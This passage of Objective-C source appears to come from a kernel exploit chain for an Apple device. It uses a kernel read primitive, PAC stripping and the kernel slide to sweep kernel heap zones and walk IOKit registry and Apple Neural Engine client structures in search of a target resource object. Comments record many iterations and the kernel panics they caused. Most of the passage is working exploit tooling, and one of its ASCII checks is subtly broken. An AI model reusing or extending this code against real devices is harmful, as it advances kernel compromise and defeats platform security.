            // beta153: the win+0xb78/+0x1008/+0x1030... +8 objects (the
            // 0xfe0037/0xfe0055 band). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC7SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal7N]];
            for (NSUInteger vi = 0; vi < gRouteBRecVal7N; vi += 1)
                zweep("rec7", gRouteBRecVal7[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC7SWEEP done", tag]];
            // beta154: ALL win+0x1000-0x1538 plausible heap objects (any
            // field, any band). Sweep each +/-0x200 (cap 32).
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC8SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecVal8N]];
            for (NSUInteger vi = 0;
                 vi < gRouteBRecVal8N && vi < 32; vi += 1)
                zweep("rec8", gRouteBRecVal8[vi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ REC8SWEEP done", tag]];
            // beta155: ALL plausible heap objects in the whole window
            // (win+0x0..0x2000). Sweep the first 48 each +/-0x100.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINALLSWEEP start n=%lu", tag,
                (unsigned long)gRouteBWinAllN]];
            for (NSUInteger vi = 0;
                 vi < gRouteBWinAllN && vi < 48; vi += 1)
                zweep("winall", gRouteBWinAll[vi], 0x100);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINALLSWEEP done", tag]];
            // beta156: the SLOT objects (probe node slot=3..29). Sweep
            // each +/-0x200 with the family vtable classifier.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ NODESWEEP start n=%lu", tag,
                (unsigned long)gRouteBNodeObjsN]];
            for (NSUInteger ni = 0; ni < gRouteBNodeObjsN; ni += 1)
                zweep("nodeobj", gRouteBNodeObjs[ni], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ NODESWEEP done", tag]];
            // beta157: the win+0x1528/0x1530/0x1538 tail objects (the
            // 0xfe30a8/0xfe31ae band). Sweep each +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINTAILSWEEP start n=%lu", tag,
                (unsigned long)gRouteBWinTailN]];
            for (NSUInteger ti = 0; ti < gRouteBWinTailN; ti += 1)
                zweep("wintail", gRouteBWinTail[ti], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINTAILSWEEP done", tag]];
            // beta158: the RECORD-array field-2 objects (cobj+0x610/0x630/
            // 0x650... -- the record's field-2 objects). Sweep each
            // +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECF2SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecF2N]];
            for (NSUInteger fi = 0; fi < gRouteBRecF2N; fi += 1)
                zweep("recf2", gRouteBRecF2[fi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECF2SWEEP done", tag]];
            // beta159: the RECORD-array field-3 objects (cobj+0x618/0x638/
            // 0x658... -- the record's field-3 objects). Sweep each
            // +/-0x200.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECF3SWEEP start n=%lu", tag,
                (unsigned long)gRouteBRecF3N]];
            for (NSUInteger fi = 0; fi < gRouteBRecF3N; fi += 1)
                zweep("recf3", gRouteBRecF3[fi], 0x200);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECF3SWEEP done", tag]];
            }  // kRouteBHeapDiscovery (legacy RECSWEEP sweeps)
            // beta164: DFS the win+0xb78/+0x1008/+0x1030 +8 objects (the
            // 0xfe0037-band kernel-heap objects, collected since beta153
            // but never walked). Shared passStart budget: routeBDFS gives
            // up 4 s after pass start.
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECDF DFS start n=%lu", tag,
                (unsigned long)gRouteBRecVal7N]];
            // beta167: ROOT CENSUS instead of the child-following DFS.
            // chain-111414 died in the DFS (panic-full-111452: zalloc
            // per-cpu allocation -- a child pointer led into the per-cpu
            // zone, and any carrier read there panics). The census reads
            // only each root's w0/w18 (vtable-region check) + isa name:
            // ~8 reads x 24 objects, no children, no window scans.
            for (NSUInteger di = 0; di < gRouteBRecVal7N; di += 1) {
                uint64_t robj = gRouteBRecVal7[di];
                // beta168: full 7-word dump with per-word ASCII flag.
                // census[0] held "e.driver" and census[23] "NVMe" at
                // +0x18 -- the 0xfe0037 band is IOKit driver/registry
                // bookkeeping. The full strings name the registry
                // entries; the ANE one is the route to the resource.
                for (size_t j = 0; j < 7; j += 1) {
                    uint64_t rw = 0;
                    [self routeBReadQword:robj + j * 8 value:&rw];
                    char ascii[9] = {0};
                    int printable = 0;
                    memcpy(ascii, &rw, 8);
                    for (int b = 0; b < 8; b += 1)
                        if (ascii[b] < 0x20 || ascii[b] > 0x7e) {
                            printable = 0; break;
                        }
                    printable = 1;
                    if (printable && rw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ RECDF str[%lu]+%02zx=%@ '%s'",
                            tag, (unsigned long)di, j * 8,
                            KRWHex64(rw), ascii]];
                    else if (rw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ RECDF w[%lu]+%02zx=%@", tag,
                            (unsigned long)di, j * 8, KRWHex64(rw)]];
                }
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECDF DFS done", tag]];
            // beta172: REGWALK -- beta171 decoded the record shape:
            // {next, counter 0x000000XX00000001, name[40] inline}, and
            // +0x00 is the NEXT entry of the driver-name registry list
            // (NANDConfigAccess -> AppleSPIMI -> AppleD?alogPMU, counters
            // 0x92/0x9e/0x9d). Walk the whole list (~160 records, 6 reads
            // each), emit every name, and dump the 4 words BEFORE an
            // ANE-named record (the node likely extends backwards -- the
            // service pointer may sit right before the next pointer).
            {
                uint64_t wstart = 0;
                for (NSUInteger di = 0;
                     di < gRouteBRecVal7N && !wstart; di += 1) {
                    uint64_t rn = 0;
                    [self routeBReadQword:gRouteBRecVal7[di] + 0x10
                                    value:&rn];
                    if (rn == 0x6c7070612e6d6f63ULL)  // "com.appl"
                        wstart = gRouteBRecVal7[di];
                }
                if (!wstart) {
                    for (NSUInteger di = 0;
                         di < gRouteBRecVal7N && !wstart; di += 1) {
                        uint64_t rn = 0;
                        [self routeBReadQword:gRouteBRecVal7[di] value:&rn];
                        if (RouteBPointerPlausible(rn))
                            wstart = rn;
                    }
                }
                uint64_t cur = wstart;
                NSUInteger hops = 0;
                while (cur && hops < 200) {
                    char wname[41] = {0};
                    int wprint = 1;
                    for (size_t j = 2; j < 7; j += 1) {
                        uint64_t aw = 0;
                        [self routeBReadQword:cur + j * 8 value:&aw];
                        memcpy(wname + (j - 2) * 8, &aw, 8);
                        for (int b = 0; b < 8; b += 1) {
                            unsigned char c =
                                (unsigned char)wname[(j - 2) * 8 + b];
                            if (c != 0 && (c < 0x20 || c > 0x7e)) {
                                wprint = 0; break;
                            }
                        }
                        if (!wprint) break;
                    }
                    wname[40] = 0;
                    if (!wprint || !wname[0]) break;
                    uint64_t wctr = 0;
                    [self routeBReadQword:cur + 0x8 value:&wctr];
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ REGWALK[%lu] ctr=%016llx '%s'", tag,
                        (unsigned long)hops,
                        (unsigned long long)(wctr & 0xffffffff), wname]];
                    BOOL wane = strstr(wname, "ANE") != NULL;
                    if (wane) {
                        [self routeBCrumb:[NSString stringWithFormat:
                            @"ROUTE-B %@ REGWALK ANE-REC[%@] '%s'", tag,
                            KRWHex64(cur), wname]];
                        uint64_t pre[4] = {0};
                        for (size_t j = 0; j < 4; j += 1) {
                            [self routeBReadQword:cur - 0x20 + j * 8
                                            value:&pre[j]];
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ REGWALK PRE[%@]%02zx=%@", tag,
                                KRWHex64(cur), j * 8, KRWHex64(pre[j])]];
                        }
                        for (size_t j = 0; j < 2; j += 1) {
                            uint64_t pw = 0;
                            [self routeBReadQword:cur + j * 8 value:&pw];
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ REGWALK HEAD[%@]%02zx=%@", tag,
                                KRWHex64(cur), j * 8, KRWHex64(pw)]];
                        }
                        // beta174: ANE-REG-CHASE -- beta173 decoded the
                        // PRE targets: [0]=0xfe1e40-band container (3
                        // pointers), [1]=the 0x88-counter registry entry
                        // (children at +0x18/+0x28/+0x30 in the 0xfe1d3d
                        // band), [2]=a PAC'd node. Chase every plausible
                        // heap child of all 3, 2 levels deep, 3 children
                        // per node, dumping 7 words + inline name each.
                        // beta179: vtable-aware BFS -- beta174 walked the
                        // registry graph but only checked inline names.
                        // 3 levels, 4 children/node, queue 32, PAC-stripped
                        // children, and word0 of EVERY node checked against
                        // the ANE vtable family: the ANEClientHints object
                        // (ctor vptr 0x8024160) or any ANE-family object in
                        // the registry graph gets NAMED on touch.
                        uint64_t chq[64];
                        NSUInteger chqn = 0, chqi = 0;
                        for (int pi = 0; pi < 3; pi += 1)
                            if (RouteBPointerPlausible(pre[pi]) &&
                                chqn < 64)
                                chq[chqn++] = pre[pi];
                        NSUInteger chlvl = 0;
                        while (chqi < chqn && chlvl < 4) {
                            NSUInteger lvlEnd = chqn;
                            while (chqi < lvlEnd) {
                                uint64_t pt = chq[chqi++];
                                uint64_t pw0 = 0;
                                [self routeBReadQword:pt value:&pw0];
                                const char *pvt =
                                    RouteBANEVtableName(pw0, self.slide);
                                if (pvt)
                                    [self emit:[NSString stringWithFormat:
                                        @"ROUTE-B %@ ANEPRE[%lu][%@] VTHIT"
                                        " vt=%s w0=%@", tag,
                                        (unsigned long)(chqi-1),
                                        KRWHex64(pt), pvt,
                                        KRWHex64(pw0)]];
                                for (size_t j = 0; j < 16; j += 1) {
                                    uint64_t pw = 0;
                                    [self routeBReadQword:pt + j * 8
                                                    value:&pw];
                                    if (pw)
                                        [self emit:[NSString stringWithFormat:
                                            @"ROUTE-B %@ ANEPRE[%lu][%@]+%02zx=%@",
                                            tag, (unsigned long)(chqi-1),
                                            KRWHex64(pt), j * 8,
                                            KRWHex64(pw)]];
                                }
                                char pname[41] = {0};
                                int pprint = 1;
                                for (size_t j = 2; j < 7; j += 1) {
                                    uint64_t aw = 0;
                                    [self routeBReadQword:pt + j * 8
                                                    value:&aw];
                                    memcpy(pname + (j - 2) * 8, &aw, 8);
                                    for (int b = 0; b < 8; b += 1) {
                                        unsigned char c =
                                            (unsigned char)pname[(j-2)*8+b];
                                        if (c != 0 && (c < 0x20 || c > 0x7e)) {
                                            pprint = 0; break;
                                        }
                                    }
                                    if (!pprint) break;
                                }
                                pname[40] = 0;
                                if (pprint && pname[0])
                                    [self emit:[NSString stringWithFormat:
                                        @"ROUTE-B %@ ANEPRE[%lu][%@] name='%s'",
                                        tag, (unsigned long)(chqi-1),
                                        KRWHex64(pt), pname]];
                                // enqueue up to 4 plausible children
                                NSUInteger kids = 0;
                                for (size_t j = 0; j < 16 && kids < 8;
                                     j += 1) {
                                    uint64_t cw = 0;
                                    [self routeBReadQword:pt + j * 8
                                                    value:&cw];
                                    if (!RouteBPointerPlausible(cw))
                                        cw = RouteBStripPAC(cw);
                                    if (RouteBPointerPlausible(cw) &&
                                        chqn < 64) {
                                        BOOL dup = NO;
                                        for (NSUInteger q = 0; q < chqn;
                                             q += 1)
                                            if (chq[q] == cw) { dup = YES;
                                                break; }
                                        if (!dup)
                                            chq[chqn++] = cw, kids++;
                                    }
                                }
                            }
                            chlvl += 1;
                        }
                        [self routeBCrumb:[NSString stringWithFormat:
                            @"ROUTE-B %@ ANEPRE chase done nodes=%lu",
                            tag, (unsigned long)chqn]];
                        // beta175: REGZONE sweeps -- ANEPRE[1] is the
                        // 0x88-counter registry entry and ANEPRE[2] is
                        // the node that BACK-REFERENCES the container
                        // (PAC'd -> container, twice) -- both in the
                        // 0xfe29d6 band this boot (0xfe1d3d last boot).
                        // Sweep +/-0x40000 around each (64 pages each):
                        // if the ANE program resource lives in this
                        // registry zone, a VTHIT will fire.
                        // beta176: skip the boundary pages -- chain-
                        // 123451's regzone2 died on its FIRST read:
                        // panic-full-123532 zalloc.c:1272 "buffer overflows
                        // object of size 0" at the page-aligned base
                        // (a zero-size/per-cpu zone object sits on the
                        // boundary). Sweep base+0x1000, half-0x2000.
                        if (RouteBPointerPlausible(pre[1]))
                            zweep("regzone1",
                                (pre[1] & ~0xfffULL) + 0x1000,
                                0x40000 - 0x2000);
                        if (RouteBPointerPlausible(pre[2]))
                            zweep("regzone2",
                                (pre[2] & ~0xfffULL) + 0x1000,
                                0x40000 - 0x2000);
                        // beta177: CONTAINER-FIELD DUMP -- beta176:
                        // regzone1/2 both zhits=0 regions=0, so the
                        // program resource is not in the registry zone
                        // either (exclusion #2). The container
                        // (chaseContainerObj) IS the ANE user client
                        // (ANEPRE[2] back-references it twice). Dump its
                        // +0x00..0xf8 (32 words) and chase up to 6
                        // plausible pointers 1 level (7 words each):
                        // the daemon connection + resource bind table
                        // (+0x40 per the kext trace) hang off here.
                        for (size_t j = 0; j < 32; j += 1) {
                            uint64_t cw = 0;
                            [self routeBReadQword:chaseContainerObj
                                            + j * 8 value:&cw];
                            if (cw)
                                [self emit:[NSString stringWithFormat:
                                    @"ROUTE-B %@ CONTAINER[%02zx]=%@", tag,
                                    j * 8, KRWHex64(cw)]];
                        }
                        // beta178: RAW-only chase + vtable-name check.
                        // beta177 decode: the container is a 24-byte-
                        // stride PAC-signed reference table {PAC(container),
                        // counter, PAC(target), raw-target}. The RAW
                        // pointers (0xfe2366 band, every few records) are
                        // the real referenced objects -- chase those (no
                        // PAC strip, which kept re-chasing the container
                        // and the 0xfe004c26 PAC'd cluster) and check
                        // word0 against the ANE vtable family.
                        NSUInteger cchased = 0;
                        for (size_t j = 0; j < 32 && cchased < 6;
                             j += 1) {
                            uint64_t cw = 0;
                            [self routeBReadQword:chaseContainerObj
                                            + j * 8 value:&cw];
                            if (!RouteBPointerPlausible(cw)) continue;
                            cchased += 1;
                            uint64_t cw0 = 0;
                            [self routeBReadQword:cw value:&cw0];
                            const char *cvt =
                                RouteBANEVtableName(cw0, self.slide);
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ CONTAINERCH[%lu][%@] "
                                "w0=%@ vt=%s", tag,
                                (unsigned long)cchased, KRWHex64(cw),
                                KRWHex64(cw0), cvt ? cvt : "-"]];
                            for (size_t k = 0; k < 7; k += 1) {
                                uint64_t kw = 0;
                                [self routeBReadQword:cw + k * 8
                                                value:&kw];
                                if (kw)
                                    [self emit:[NSString stringWithFormat:
                                        @"ROUTE-B %@ CONTAINERCH[%lu][%02zx]"
                                        "=%@", tag,
                                        (unsigned long)cchased, k * 8,
                                        KRWHex64(kw)]];
                            }
                        }
                        // beta181: HINTS-TABLE WALK -- kext disasm (lookup
                        // fn 0x8d63898): the hints table is a {begin,end}
                        // pair; entries are 0x10-stride; entry->node;
                        // node+0x18 = handle. [ANEClientHints+0x80] =
                        // container, so the container's PAC reference
                        // targets are candidate hints tables / hint objects.
                        // Chase each distinct PAC-stripped target, VTHIT its
                        // word0, and if [T]/[T+8] look like {begin<end},
                        // walk the entries: node=*entry, read node+0x18
                        // (handle) + node+0x00 (vtable) + the node words.
                        uint64_t htgt[6];
                        NSUInteger hnt = 0;
                        for (size_t j = 0; j < 32 && hnt < 6; j += 1) {
                            uint64_t cw = 0;
                            [self routeBReadQword:chaseContainerObj
                                            + j * 8 value:&cw];
                            uint64_t ct = RouteBStripPAC(cw);
                            if (!RouteBPointerPlausible(ct)) continue;
                            BOOL dup = NO;
                            for (NSUInteger q = 0; q < hnt; q += 1)
                                if (htgt[q] == ct) { dup = YES; break; }
                            if (!dup) htgt[hnt++] = ct;
                        }
                        for (NSUInteger ti = 0; ti < hnt; ti += 1) {
                            uint64_t t = htgt[ti];
                            uint64_t tw0 = 0;
                            [self routeBReadQword:t value:&tw0];
                            const char *tvt =
                                RouteBANEVtableName(tw0, self.slide);
                            uint64_t ts = RouteBStripPAC(tw0);
                            BOOL treg = (ts >= self.slide + 0x801f000 &&
                                ts <= self.slide + 0x8026000);
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ HINTS-T[%lu][%@] w0=%@ vt=%s"
                                " region=%d", tag,
                                (unsigned long)ti, KRWHex64(t),
                                KRWHex64(tw0), tvt ? tvt : "-",
                                treg ? 1 : 0]];
                            uint64_t hbegin = RouteBStripPAC(tw0);
                            uint64_t hend = 0;
                            [self routeBReadQword:t + 8 value:&hend];
                            if (!RouteBPointerPlausible(hend))
                                hend = RouteBStripPAC(hend);
                            if (hbegin && hend && hbegin < hend &&
                                (hend - hbegin) < 0x400) {
                                NSUInteger nent = (hend - hbegin) / 0x10;
                                if (nent > 16) nent = 16;
                                for (NSUInteger e = 0; e < nent;
                                     e += 1) {
                                    uint64_t ent = hbegin + e * 0x10;
                                    uint64_t node = 0;
                                    [self routeBReadQword:ent
                                                    value:&node];
                                    if (!RouteBPointerPlausible(node))
                                        node = RouteBStripPAC(node);
                                    if (!RouteBPointerPlausible(node))
                                        continue;
                                    uint64_t nh = 0, nw0 = 0;
                                    [self routeBReadQword:node + 0x18
                                                    value:&nh];
                                    [self routeBReadQword:node
                                                    value:&nw0];
                                    const char *nvt =
                                        RouteBANEVtableName(nw0,
                                                            self.slide);
                                    [self emit:[NSString stringWithFormat:
                                        @"ROUTE-B %@ HINTS-E[%lu][%lu] "
                                        "node=%@ handle=%@ w0=%@ vt=%s",
                                        tag, (unsigned long)ti,
                                        (unsigned long)e, KRWHex64(node),
                                        KRWHex64(nh), KRWHex64(nw0),
                                        nvt ? nvt : "-"]];
                                    for (size_t k = 0; k < 6; k += 1) {
                                        uint64_t kw = 0;
                                        [self routeBReadQword:node + k * 8
                                                        value:&kw];
                                        if (kw)
                                            [self emit:[NSString
                                                stringWithFormat:
                                                @"ROUTE-B %@ HINTS-N[%lu]"
                                                "[%lu]+%02zx=%@", tag,
                                                (unsigned long)ti,
                                                (unsigned long)e,
                                                k * 8, KRWHex64(kw)]];
                                    }
                                }
                            }
                        }
                    }
                    uint64_t wnext = 0;
                    [self routeBReadQword:cur value:&wnext];
                    if (!RouteBPointerPlausible(wnext)) break;
                    cur = wnext;
                    hops += 1;
                }
                [self routeBCrumb:[NSString stringWithFormat:
                    @"ROUTE-B %@ REGWALK done hops=%lu start=%@", tag,
                    (unsigned long)hops, KRWHex64(wstart)]];
            }
            // beta160: the container's heapObj band -- sweep the 0x4000
            // pages around the container +/-0x20000 (up to 8 pages).
            // beta164: gated behind kRouteBHeapDiscovery -- the zone is
            // formally excluded (4 runs, zhits=0) and chain-102950 paniced
            // entering it (kernel data abort on a contband page hole,
            // panic-full-2027-01-02-103026).
            if (kRouteBHeapDiscovery) {
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ CONBANDSWEEP start n=%lu", tag,
                (unsigned long)gRouteBContBandN]];
            NSUInteger conSwept = 0;
            for (NSUInteger bi = 0; bi < gRouteBContBandN; bi += 1) {
                uint64_t obj = gRouteBContBand[bi];
                for (int d = -2; d <= 2 && conSwept < 8; d += 1) {
                    uint64_t base = (obj & ~0xfffffull) +
                        (uint64_t)d * 0x20000ull;
                    if (d < 0) base -= 0x1000;
                    zweep("contband", base + 0x2000, 0x2000);
                    conSwept += 1;
                }
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ CONBANDSWEEP done n=%lu", tag,
                (unsigned long)conSwept]];
            }
            // beta145: the 0xfe2513 window band (the program-load heap per
            // the kext trace). Sweep the first 16 distinct objects, each
            // +/-0x100 (256 reads each = 4k total).
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINSWEEP start n=%lu", tag,
                (unsigned long)gRouteBWinBandN]];
            for (NSUInteger wi = 0;
                 wi < gRouteBWinBandN && wi < 16; wi += 1)
                zweep("winband", gRouteBWinBand[wi], 0x100);
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ WINSWEEP done", tag]];
            // beta146: BAND SWEEP -- 0x4000 pages around the distinct
            // window/record-array heap objects (the program-load heap).
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ BANDSWEEP start n=%lu", tag,
                (unsigned long)gRouteBWinBandN]];
            NSUInteger bandSwept = 0;
            for (NSUInteger bi = 0;
                 bi < gRouteBWinBandN && bandSwept < 8; bi += 1) {
                uint64_t b = gRouteBWinBand[bi] & ~0x3fffULL;
                BOOL dup = NO;
                for (NSUInteger si = 0; si < gRouteBBandNSwept; si += 1)
                    if (gRouteBBandSwept[si] == b) dup = YES;
                if (dup) continue;
                gRouteBBandSwept[gRouteBBandNSwept++] = b;
                bandSwept += 1;
                zweep("band", b + 0x2000, 0x2000);
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ BANDSWEEP done n=%lu", tag,
                (unsigned long)bandSwept]];
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ RECSWEEP done nb=%lu", tag,
                (unsigned long)gRouteBHeapBN]];
            // beta101: THE VALUE BAND. The container's record array
            // (+0x600.., 0x20-stride {PAC(slots), counter, PAC(val),
            // heapPtr}) holds values that are INTERIOR pointers into the
            // 0xfe0046d-474/47ea band -- the same band the slot table
            // references. The ANE program/resource object should be a
            // value-band object. Dump (val-0x40)..(val+0x40) and vtable-
            // check EVERY 8-byte slot (the object header may sit before
            // the interior pointer). ~16 values x 20 reads.
            NSMutableSet<NSNumber *> *valSeen = [NSMutableSet set];
            NSUInteger valDumped = 0;
            for (size_t off = 0x600; off <= 0x800; off += 0x20) {
                // beta135: cap 20 -> 6 (string heap decoded; 6 vals prove
                // the band).
                if (valDumped >= 6) break;
                uint64_t raw = 0;
                [self routeBReadQword:cobj + off + 0x10 value:&raw];
                uint64_t val = RouteBStripPAC(raw);
                if (!RouteBIsKernelVA(val)) continue;
                uint64_t band = (val >> 32) & 0xffff;
                if (band < 0xfd00 || band > 0xfeff) continue;
                NSNumber *key = @(val & ~0x3ffULL);
                if ([valSeen containsObject:key]) continue;
                [valSeen addObject:key];
                valDumped += 1;
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ val[%lu] rec=+0x%03zx val=%@", tag,
                    (unsigned long)valDumped, off, KRWHex64(val)]];
                // beta101c: val-band values are interior pointers
                // (can be odd / 4 mod 8); align the dump base to 8 so no
                // read straddles a zone object boundary (Law 4).
                uint64_t valBase = (val - 0x40) & ~0x7ULL;
                NSUInteger valNonzero = 0, valFailed = 0;
                for (size_t j = 0; j < 16; j += 1) {
                    uint64_t hw = 0;
                    uint64_t a = valBase + j * 8;
                    // beta102: restore the read the beta101c edit dropped
                    // (chain-221521's val dumps were empty because this
                    // line was missing -- not because the band was zero).
                    if (![self routeBReadQword:a value:&hw]) valFailed += 1;
                    if (hw) {
                        valNonzero += 1;
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ val[%lu] %+03zx=%@", tag,
                            (unsigned long)valDumped,
                            (ssize_t)(a - val), KRWHex64(hw)]];
                    }
                    if (RouteBANEVtableRegion(hw, self.slide))
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ val[%lu] VT-REG at %+03zx v=%@", tag,
                            (unsigned long)valDumped,
                            (ssize_t)(a - val), KRWHex64(hw)]];
                }
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ val[%lu] rec=+0x%03zx val=%@ nz=%lu fl=%lu",
                    tag, (unsigned long)valDumped, off, KRWHex64(val),
                    (unsigned long)valNonzero, (unsigned long)valFailed]];
            }
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ val-chase done dumped=%lu", tag,
                (unsigned long)valDumped]];
        }
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B %@ cnode-all done", tag]];
    } else {
        uint64_t hints = [self routeBReadStrip:uc + 0x80];
        uint64_t container = hints ? [self routeBReadStrip:hints + 0x80] : 0;
        if (!RouteBIsKernelVA(hints) || !RouteBIsKernelVA(container)) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ FAIL hints chain hints=%@ container=%@", tag,
                KRWHex64(hints), KRWHex64(container)]];
            return;
        }
        slots = [self routeBReadStrip:container + 0x00];
        uint64_t maskRaw = 0;
        [self routeBReadQword:container + 0x08 value:&maskRaw];
        mask = maskRaw & 0xffffffffULL;
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ hints=%@ container=%@ slots=%@ mask=%llu", tag,
            KRWHex64(hints), KRWHex64(container), KRWHex64(slots),
            (unsigned long long)mask]];
        if (!RouteBIsKernelVA(slots) || mask == 0 || mask > 0xfffff) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ FAIL container shape slots=%@ mask=%llu", tag,
                KRWHex64(slots), (unsigned long long)mask]];
            return;
        }
    }

    // 4. node walk. Slots are node pointers (may chain via +0x00 on
    //    collision -- followed one level).
    const size_t resourceOffsets[] = {0x08, 0x10, 0x20, 0x28, 0x30};
    NSUInteger nodeCount = 0, resCount = 0, bandHits = 0, repairs = 0;
    NSUInteger resOffHit[6] = {0};  // index 5 = "other"
    uint64_t firstBaked = 0;
    NSUInteger firstBakedOff = 0;
    NSUInteger nodeBails = 0;
    NSUInteger resDiag = 0;   // beta115: cand vtable diagnostics budget
    // beta89: the chased container's mask field is unreliable (static table,
    // mask=1) while the probe found real nodes at slots 2..31 -- walk
    // max(mask, 31).
    // beta102: mask can be garbage (chain-221521: mask=196612 -> ~196k
    // slot reads of fuse exposure). The probe's real nodes sat <=31;
    // cap the walk at 4096 slots.
    // beta137: cap 4096 -> 64. Real nodes sat at slots 3-29 in EVERY
    // clean run; the garbage-mask boots (chain-221521 mask=196612,
    // 052424/053636) burned the 4096-slot exploration = ~5k reads
    // (~25 ms) -- the deterministic freeze zone (both runs died at
    // exactly seq 6656, ~5k reads after chase done at 1687).
    uint64_t slotEnd = mask > 31 ? mask : 31;
    if (slotEnd > 64) slotEnd = 64;
    for (uint64_t slot = 0; slot <= slotEnd; slot += 1) {
        uint64_t node = [self routeBReadStrip:slots + slot * 8];
        if ((slot & 511) == 511) {
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ walk progress slot=%llu nodes=%lu", tag,
                (unsigned long long)slot, (unsigned long)nodeCount]];
        }
        if (!node) continue;
        // beta87 Law-2/4/5 gate (panic 185522: copy_validate 162944 family
        // -- a torn slot value 0xffffdb52... passed ungated, the carrier
        // hung on it, and the ~25 s fuse panicked copyio.c:410). Real
        // nodes are 8-aligned heap/kernel-band pointers.
        if (!RouteBPointerPlausible(node)) {
            nodeBails += 1;
            if (nodeBails <= 16) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ BAIL-SLOT slot=%llu node=%@", tag,
                    (unsigned long long)slot, KRWHex64(node)]];
            }
            continue;
        }
        for (NSUInteger level = 0; level < 2 && node; level += 1) {
            nodeCount += 1;
            uint64_t handle = 0;
            [self routeBReadQword:node + 0x18 value:&handle];
            // beta115: NODE CONTENT DUMP. The handles are ARM64 code
            // (0xd503237f/0xd65f03c0/0xaa0803f0) -- these slots look like
            // function-pointer-table entries, not ANE program-resource
            // containers, and every cand vtable missed the hardcoded
            // 0x801f328. Dump node+0x00..0x38 for the first 16 nodes so
            // the real node layout is on media.
            if (nodeCount <= 16) {
                for (size_t j = 0; j < 7; j += 1) {
                    uint64_t nw = 0;
                    [self routeBReadQword:node + j * 8 value:&nw];
                    if (nw)
                        [self emit:[NSString stringWithFormat:
                            @"ROUTE-B %@ node[%llu]+%02zx=%@", tag,
                            (unsigned long long)nodeCount, j * 8,
                            KRWHex64(nw)]];
                }
            }
            uint64_t resource = 0;
            NSUInteger resOff = 0;
            for (size_t i = 0; i < sizeof(resourceOffsets) / sizeof(resourceOffsets[0]); i += 1) {
                uint64_t cand = [self routeBReadStrip:node + resourceOffsets[i]];
                if (!RouteBPointerPlausible(cand)) continue;
                uint64_t vptr = 0;
                [self routeBReadQword:cand value:&vptr];
                // beta115: CAND DIAGNOSTICS -- classify the cand's vptr
                // and dump its head. 24-cand budget.
                if (resDiag < 24) {
                    resDiag += 1;
                    uint64_t vs = RouteBStripPAC(vptr);
                    const char *cls = "?";
                    if (vs >= self.slide + 0xfffffe0008468000ULL &&
                        vs < self.slide + 0xfffffe000b39c000ULL) cls = "TEXT";
                    else if ((vs >> 32) >= 0xfd00 && (vs >> 32) <= 0xfeff)
                        cls = "HEAP";
                    else if (vs >= self.slide + 0xfffffe0007e00000ULL &&
                             vs < self.slide + 0xfffffe0008468000ULL)
                        cls = "TEXTDATA";
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ CAND node#%lu off=0x%02zx cand=%@ "
                         "vptr=%@ cls=%s", tag, (unsigned long)nodeCount,
                        resourceOffsets[i], KRWHex64(cand),
                        KRWHex64(vptr), cls]];
                    for (size_t j = 1; j < 4; j += 1) {
                        uint64_t cw = 0;
                        [self routeBReadQword:cand + j * 8 value:&cw];
                        if (cw)
                            [self emit:[NSString stringWithFormat:
                                @"ROUTE-B %@ CANDQ node#%lu off=0x%02zx +%02zx=%@",
                                tag, (unsigned long)nodeCount,
                                resourceOffsets[i], j * 8, KRWHex64(cw)]];
                    }
                }
                if (RouteBVtableHit(vptr, kRouteBVtableResource, self.slide)) {
                    resource = cand; resOff = resourceOffsets[i];
                    break;
                }
            }
            if (resCount < 3) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ node#%lu slot=%llu handle=%@ res=%@ off=0x%02zx",
